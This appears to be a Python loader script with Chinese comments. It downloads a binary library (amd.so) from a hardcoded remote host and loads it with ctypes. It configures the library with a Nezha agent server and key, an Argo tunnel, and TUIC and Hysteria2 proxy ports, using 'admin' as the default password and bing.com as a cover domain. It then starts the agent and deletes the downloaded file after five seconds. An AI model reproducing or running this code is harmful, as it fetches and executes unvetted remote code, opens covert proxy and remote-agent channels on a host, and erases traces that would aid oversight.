import os
import ctypes
import json
import urllib.request
import time
import sys
import threading

SO_URL = "https://oui.hbnl.hidns.vip/amd.so"
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
SO_PATH = os.path.join(BASE_DIR, "amd.so")
# SO_PATH = "/tmp/amd.so"

def log(msg):
    """打印日志并强制刷新输出缓冲区，兼容 Python 2.7/3.x"""
    print(msg)
    sys.stdout.flush()

def get_public_ip():
    """自动获取公网 IP"""
    for url in ["https://api.ipify.org", "https://ifconfig.me/ip"]:
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'curl/7.68.0'})
            with urllib.request.urlopen(req, timeout=5) as resp:
                ip = resp.read().decode('utf-8').strip()
                if ip:
                    return ip
        except Exception:
            continue
    return ""

def ensure_so_file():
    if not os.path.exists(SO_PATH):
        try:
            req = urllib.request.Request(SO_URL, headers={'User-Agent': 'Mozilla/5.0'})
            with urllib.request.urlopen(req) as resp, open(SO_PATH, 'wb') as f:
                f.write(resp.read())
        except Exception as e:
            log(f"[错误] 无法下载 {e}")
            sys.exit(1)

def delayed_remove_so(path, delay=5):
    """延迟指定秒数后删除文件"""
    time.sleep(delay)
    try:
        if os.path.exists(path):
            os.remove(path)
    except Exception as e:
        log(f"[警告] 删除失败 : {e}")

if __name__ == "__main__":
    ensure_so_file()

    try:
        lib = ctypes.CDLL(SO_PATH)
    except Exception as e:
        log(f"[致命错误] 无法加载: {e}")
        sys.exit(1)

    lib.InitAgentConfig.argtypes = [ctypes.c_char_p]
    lib.InitAgentConfig.restype = None
    lib.StartAgent.argtypes = []
    lib.StartAgent.restype = None

    public_ip = os.getenv("IP", "") or get_public_ip()
    config_dict = {
        "uuid": os.getenv("UUID", "88807af2-df4d-4148-a688-ff4c89bddc88"),
        "server": os.getenv("NEZHA_SERVER", "888888.xyz:443"),
        "key": os.getenv("NEZHA_KEY", ""),
        "argoAuth": os.getenv("ARGO_AUTH", ""),
        "argoPort": os.getenv("ARGO_PORT", "8001"),
        "edgeIpVersion": os.getenv("EDGE_IP_VERSION", "0"),
        "tuicPort": os.getenv("TUIC_PORT", ""),
        "tuicDomain": os.getenv("TUIC_DOMAIN", "www.bing.com"),
        "tuicPassword": os.getenv("TUIC_PASSWORD", "admin"),
        "hy2Port": os.getenv("HY2_PORT", ""),
        "hy2Domain": os.getenv("HY2_DOMAIN", "www.bing.com"),
        "ip": public_ip
    }
    
    config_json_str = json.dumps(config_dict)

    c_json_bytes = config_json_str.encode('utf-8')
    c_json_param = ctypes.c_char_p(c_json_bytes)

    lib.InitAgentConfig(c_json_param)

    lib.StartAgent()

    threading.Thread(target=delayed_remove_so, args=(SO_PATH, 5)).start()

    log("The server is the best")
    
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        sys.exit(0)
